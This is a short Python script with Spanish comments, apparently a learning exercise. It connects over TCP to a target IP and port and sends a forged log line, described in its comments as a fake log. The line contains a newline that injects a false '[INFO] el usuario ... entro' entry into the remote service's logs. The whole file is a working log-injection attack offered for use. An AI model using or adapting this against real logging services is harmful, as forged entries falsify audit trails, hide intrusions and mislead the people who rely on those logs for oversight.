import sys
import socket 
#aqui declaramos las variables que vamos a usar tanto como los datos del objetivo como el log que le vamos a meter 
user = sys.argv[1]
ip = sys.argv[2]
puerto =int (sys.argv[3])
fake_log = f"kevin\n[INFO] el usuario {user} entro "
try:
    
    #aqui declaramos la variable sockete con los parametros que va a usar socket  y luego hacemos la conexion y le decimos send que es envia y le damos la variable del log falsso 
    sockete = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sockete.connect((ip,puerto))
    sockete.send(fake_log.encode('utf-8'))
    sockete.close()
    #aqui agregamos una exepcion para que se pare si la señal con el otro dispositivo no esta funcionando se corte
except ConnectionRefusedError:
   print("error saliendo ...")
   sockete.close()
except KeyboardInterrupt:
  print("saliendo ...")
  sockete.close()
